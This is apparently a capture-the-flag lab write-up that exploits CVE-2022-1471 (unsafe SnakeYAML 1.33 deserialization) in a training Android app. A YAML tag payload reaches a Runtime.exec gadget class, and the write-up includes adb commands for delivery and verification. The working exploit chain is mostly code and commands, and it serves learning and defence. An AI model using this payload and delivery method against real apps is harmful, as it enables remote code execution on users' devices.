# Config Editor Writeup

**Difficulty:** Medium
**Target:** com.mobilehackinglab.configeditor (Android app on emulator-5554)
**Objective:** Achieve remote code execution through a vulnerable third-party library.

---

## Installing and Identifying the App

The lab provides an APK. I installed it on the emulator and confirmed the package name.

```
adb devices
adb install com.mobilehackinglab.configeditor.apk
adb shell pm list packages | grep hacking
```

The output shows the package is installed as `com.mobilehackinglab.configeditor`.

---

## Static Analysis of the Manifest

I read `AndroidManifest.xml` first. Three settings matter for this lab.

The app is marked `android:debuggable="true"`. This allows `run-as` access to the app's private directories, which I use later to verify execution.
![alt text](image.png)
`MainActivity` is exported and has an intent filter for `android.intent.action.VIEW` with the `file`, `http`, and `https` schemes and the `application/yaml` MIME type. Any app or browser can send the app a link to a YAML file.

The app requests `MANAGE_EXTERNAL_STORAGE`, `READ_EXTERNAL_STORAGE`, and `WRITE_EXTERNAL_STORAGE`. This matters during delivery.

---

## Decompiling the APK

I decompiled the APK with JADX.

```
jadx -d src com.mobilehackinglab.configeditor.apk
```

The app is written in Kotlin. The relevant classes are `MainActivity`, `CopyUtil`, and `LegacyCommandUtil`.

---

## Tracing the Intent to the YAML Parser

`MainActivity.handleIntent()` reads the intent data when the action is `VIEW`. It passes the URI to `CopyUtil.copyFileFromUri()`.

`CopyUtil.copyFileFromUri()` opens the URL, downloads it into the public Downloads directory using the last path segment as the file name, and then calls `loadYaml()` on the result.

`MainActivity.loadYaml()` parses the file like this:

```java
DumperOptions opts = new DumperOptions();
opts.setDefaultFlowStyle(DumperOptions.FlowStyle.BLOCK);
opts.setIndent(2);
opts.setPrettyFlow(true);
Yaml yaml = new Yaml(opts);
Object deserializedData = yaml.load(inputStream);
String serializedData = yaml.dump(deserializedData);
```

The call to `yaml.load()` has no `SafeConstructor`, no tag inspector, and no type allow-list. Any tag in the file is resolved to a Java class.

The data flow is: intent URI, then download, then `yaml.load()`, then whatever object the YAML names.

---

## Identifying the Third-Party Library

The app bundles the `org/yaml/snakeyaml` package. I needed the exact version to know which known issues apply.

I listed the decompiled classes and compared them against SnakeYAML release jars from Maven Central, versions 1.26 through 1.33. Version 1.33 matched with zero differing classes. The earlier releases each differed by at least one class.

```
for v in 1.26 1.27 1.28 1.29 1.30 1.31 1.32 1.33; do
  curl -sSL -o sy-$v.jar https://repo1.maven.org/maven2/org/yaml/snakeyaml/$v/snakeyaml-$v.jar
  unzip -Z1 sy-$v.jar | grep '\.class$' | grep -v '\$' | sed 's|\.class$||' | sort > v$v.txt
  echo "$v: $(comm -3 mine.txt v$v.txt | wc -l) diffs"
done
```

SnakeYAML 1.33 is affected by CVE-2022-1471. The default `Yaml` constructor can instantiate arbitrary classes named in YAML tags. The fix is in 2.0.

---

## Finding a Gadget in the App

With an unsafe constructor, I need a class in the app whose constructor does something useful with a single string. I searched the decompiled sources for dangerous calls.

`LegacyCommandUtil` has one constructor:

```java
public LegacyCommandUtil(String command) {
    Runtime.getRuntime().exec(command);
}
```

The class is annotated `@Deprecated(level = ERROR, message = "Command Util is unsafe and should not be used")`, but it is still in the APK and it is still on the classpath. The annotation does not remove it at runtime.

---

## Building the Payload

SnakeYAML accepts a tag that names a class and passes a scalar to a matching constructor. A single-string constructor receives the scalar as its argument.

The payload is saved as `exploit/payload.yml`:

```yaml
# Config Editor RCE - CVE-2022-1471 (SnakeYAML 1.33 unsafe load)
# The app calls new Yaml(options).load() with no SafeConstructor. The tag below
# makes SnakeYAML instantiate com.mobilehackinglab.configeditor.LegacyCommandUtil
# with a String argument; its constructor calls Runtime.getRuntime().exec(arg).
!!com.mobilehackinglab.configeditor.LegacyCommandUtil "/system/bin/touch /data/data/com.mobilehackinglab.configeditor/cache/pwned"
```
![alt text](image-1.png)
`Runtime.exec(String)` splits the string on whitespace and does not start a shell. The command must be a binary path followed by plain arguments. `/system/bin/touch` exists on Android and creates the marker file in the app's cache directory.

### Local Check Before the Emulator

Before using the emulator, I tested the payload on the host with the same library version. I compiled a stand-in for `LegacyCommandUtil` with the same String constructor and ran SnakeYAML 1.33 against the payload.

The first run failed. The path `/data/data/...` does not exist on the host, so `Runtime.exec` threw an `IOException` before `load()` returned. This is expected, because the payload targets Android. I then used a host path for the local test:

```
sed 's|/system/bin/touch /data/data/com.mobilehackinglab.configeditor/cache/pwned|/bin/touch /tmp/cfg/poc/LOCAL_PWNED|' payload.yml > p3.yml
java -cp classes:sy-1.33.jar DumpTest p3.yml
ls | grep LOCAL_PWNED
```

The local run completed and `LOCAL_PWNED` was created. A second test confirmed that `dump()` runs without error on the returned object when the app's exact `DumperOptions` are used.

---

## Delivery

The app writes the downloaded file into the public Downloads folder. On Android 11 and later, that needs the all-files-access permission. Without it, the download fails and the app never calls `loadYaml()`. The manifest declares `MANAGE_EXTERNAL_STORAGE`, but the permission must be granted manually with `appops`.

```
adb shell appops set com.mobilehackinglab.configeditor MANAGE_EXTERNAL_STORAGE allow
```

I then served the payload over HTTP from the host.

```
cd exploit
python3 -m http.server 8000
```

The emulator reaches the host at `10.0.2.2`. I sent the intent that the manifest filter accepts:

```
adb shell am start -a android.intent.action.VIEW \
  -d "http://10.0.2.2:8000/payload.yml" -t application/yaml \
  com.mobilehackinglab.configeditor/.MainActivity
```

The server log shows the app requested the file:

```
127.0.0.1 - - "GET /payload.yml HTTP/1.1" 200 -
```

---

## Verification

I checked the app's private cache directory. The app is debuggable, so `run-as` can read it.

```
adb shell run-as com.mobilehackinglab.configeditor ls -l cache/
```

Output:

```
total 4
-rw------- 1 u0_a148 u0_a148_cache 0 2026-12-01 21:24 pwned
```
![alt text](image-2.png)
The file `pwned` exists and is owned by the app's UID (`u0_a148`). The command ran inside the app process, so this confirms remote code execution through the library.

If the file is missing, check the logs for the load error:

```
adb logcat -s MainActivity
```

An "Error loading YAML" line means the YAML was downloaded but failed to load, usually because of a permissions or delivery problem.
